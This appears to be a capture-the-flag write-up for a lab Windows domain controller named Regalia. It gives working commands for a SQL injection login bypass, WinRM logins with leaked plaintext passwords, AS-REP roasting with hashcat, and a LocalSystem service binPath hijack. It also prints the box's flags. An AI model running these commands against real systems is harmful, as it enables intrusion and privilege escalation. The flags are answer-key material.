![cover](images/regalia/cover.jpg)

## Overview

<strong>Difficulty:</strong> Medium | <strong>OS:</strong> Windows | <strong>Points:</strong> 50

Regalia is a medium Windows domain controller running a PHP staff portal on IIS. The chain is a SQL injection in the login form, plaintext staff passwords in the portal database, an account that reuses one of those passwords, and a Windows service hijack for SYSTEM. The box is a DC, so the final service runs as LocalSystem on the domain controller itself.

![the Regalia machine page on the competition platform](images/regalia/platform_page.png)

## Recon

```bash
# Nmap 7.98 scan initiated Sun Dec 13 16:49:31 2026 as: nmap -Pn -p- --min-rate 2000 -T4 -oN nmap_full.txt 10.10.112.28
Nmap scan report for 10.10.112.28
Host is up (0.23s latency).
Not shown: 65515 filtered tcp ports (no-response)
PORT      STATE SERVICE
53/tcp    open  domain
80/tcp    open  http
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
49664/tcp open  unknown
49668/tcp open  unknown
60780/tcp open  unknown
60781/tcp open  unknown
60798/tcp open  unknown
60801/tcp open  unknown

# Nmap done at Sun Dec 13 16:52:29 2026 -- 1 IP address (1 host up) scanned in 178.30 seconds
```

The reverse name on this address is a stale platform PTR from an earlier spawn on the same lab IP, so we go by the IP and the service set.

The port set is a domain controller. SMB confirms the host and domain.

```bash
$ nxc smb 10.10.112.28
SMB 10.10.112.28 445 DC01 [*] Windows Server 2022 Build 20348 (name:DC01) (domain:regalia.ulfr) (signing:True)
```

Port 80 is a PHP portal, the Royal Lands Registry.

```bash
$ curl -s http://regalia.ulfr/ | grep -o "<title>.*</title>"
<title>Royal Lands Registry</title>
```

![the scan and the portal title](images/regalia/t1_recon.png)

## Foothold: the login injection

`login.php` builds its query with string concatenation. The source calls it the legacy SSO bridge query. A quote in the username plus a comment terminator removes the password check from the query.

```bash
$ curl -s -X POST http://regalia.ulfr/login.php --data "username=s.hamilton'--&password=x" -i | head -1
HTTP/1.1 302 Found
```

The redirect is to `dashboard.php`. We are the portal administrator without a password.

![the staff portal login with the SQLi payload](images/regalia/login_filled.png)

![the staff dashboard behind the SQLi bypass](images/regalia/dashboard_bypassed.png)

The dashboard renders the staff table, and the database behind it stores the staff passwords in plain text. The portal news article on the SSO bridge migration says the password column synchronises with the directory, which makes this table a live AD password store.

```bash
s.hamilton   Portal Administrator   ZxUanJMDiPfVByT6tI3dWemjKHg27R1GAozL904kX5E8wqCpruFcvOQhlNbY
e.finch      Registry Clerk         F1nch@Regal2024!
r.valentine  Registrar              V@lent1neRegal
j.pope       Archives Officer       P0pe!Archive24
```

![the authenticated land records page](images/regalia/records.png)

## User access as e.finch

e.finch is a member of Remote Management Users, so the plaintext password goes straight to WinRM.

```bash
$ nxc winrm 10.10.112.28 -u e.finch -p 'F1nch@Regal2024!'
WINRM  10.10.112.28 5985 DC01 [+] regalia.ulfr\e.finch:F1nch@Regal2024! (Pwn3d!)
$ nxc winrm 10.10.112.28 -u e.finch -p 'F1nch@Regal2024!' -X 'type C:\Users\e.finch\Desktop\user.txt'
nestcon{user_cb94060a7d6b74ec}
```

![WinRM as e.finch and the user flag](images/regalia/t2_user.png)

e.finch is not local admin. SCM, scheduled tasks and CIM are denied, and there is no SeImpersonate token to play with. One corner of the box is writable: `C:\RoyalRegistry` and its `RegistryBackup$` SMB share.

## Enumeration: the service account

The service account that matters is `svc_registrar`. On the competition build it had Kerberos preauthentication disabled, so an AS-REP roast and a rockyou run with the dive rule cracked it.

```bash
$ impacket-GetNPUsers regalia.ulfr/svc_registrar -no-pass -dc-ip 10.10.112.28
$krb5asrep$23$svc_registrar@REGALIA.ULFR:...
$ hashcat -m 18200 asrep.hash rockyou.txt -r dive.rule
Registr@r2024
```

On this build the preauth flag is set and that crack is dead. The password is still in front of us: svc_registrar reuses j.pope's portal password.

```bash
$ nxc smb 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24'
SMB  10.10.112.28 445 DC01 [+] regalia.ulfr\svc_registrar:P0pe!Archive24
```

Same account, same lane, one less crack. svc_registrar is also a Remote Management Users member, so we can run commands through WinRM.

## Privilege escalation: hijacking RoyalSyncSvc

svc_registrar has change configuration and start rights on exactly one service, `RoyalSyncSvc`. The service runs as LocalSystem, and its binary path can be rewritten by an account with those rights. First, the current configuration:

```bash
$ nxc winrm 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24' -X 'sc.exe qc RoyalSyncSvc'
SERVICE_NAME: RoyalSyncSvc
START_TYPE       : 3  DEMAND_START
BINARY_PATH_NAME : C:\Windows\System32\timeout.exe /t 86400 /nobreak
SERVICE_START_NAME : LocalSystem
```

Point the binary path at a command that copies the root flag into the backup share. Then start the service.

```bash
$ nxc winrm 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24' -X \
  'sc.exe config RoyalSyncSvc binPath= "cmd.exe /c copy /Y C:\Users\Administrator\Desktop\root.txt C:\RoyalRegistry\backup\rootflag.txt"'
[SC] ChangeServiceConfig SUCCESS
$ nxc winrm 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24' -X 'sc.exe start RoyalSyncSvc'
[SC] StartService FAILED 1053:
```

<strong>Download:</strong> [sr_exec.bat](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/regalia/sr_exec.bat)

The 1053 is cosmetic. cmd exits without a service dispatcher, so the service manager reports a timeout, but the copy already ran as SYSTEM. The RegistryBackup$ share carries the result out:

```bash
$ smbclient //10.10.112.28/RegistryBackup$ -U 'REGALIA\e.finch%F1nch@Regal2024!' -c 'get rootflag.txt'
nestcon{root_a3aadabdbeb29d1f}
```

The direct read of root.txt as e.finch is blocked by an explicit deny ACE on the file. That is why the SYSTEM copy is the read.

![the service hijack and the SYSTEM copy of the root flag](images/regalia/t3_root.png)

Restore the original binary path so the service does not stay hijacked:

```bash
$ nxc winrm 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24' -X \
  'sc.exe config RoyalSyncSvc binPath= "C:\Windows\System32\timeout.exe /t 86400 /nobreak"'
[SC] ChangeServiceConfig SUCCESS
```

## Decoys

The dashboard says the crown archive share is serviced nightly by RoyalSync. That story hands you svc_crown credentials that do authenticate against the domain, but the nightly job never fires. Waiting for it is wasted time. The service is only useful for its config rights. There is also a flag injection script in `C:\Ulfr`, `inject-flag.ps1`, which resets e.finch's password, restores the service binary path after a hijack, and scrubs shadow credential keys on spawn. Clean up after the hijack if you want the box to behave on the next run.

## Flags

```bash
user  nestcon{user_cb94060a7d6b74ec}
root  nestcon{root_a3aadabdbeb29d1f}
```

## Attack chain

```bash
Nmap --> 53, 80, 88, 389, 445, 5985, 9389 (domain controller, regalia.ulfr)
  |
  v
PHP portal login.php --> string-concatenated SSO query --> username=s.hamilton'-- bypass
  |
  v
staff table with plaintext, AD-synced passwords
  |
  v
e.finch / F1nch@Regal2024! --> Remote Management Users --> WinRM --> user flag
  |
  v
svc_registrar reuses j.pope's portal password
  |
  v
ChangeConfig + Start on RoyalSyncSvc (LocalSystem)
  |
  v
sc config binPath --> cmd /c copy root.txt to RegistryBackup$
  |
  v
sc start --> SYSTEM copy --> root flag --> restore binPath
```
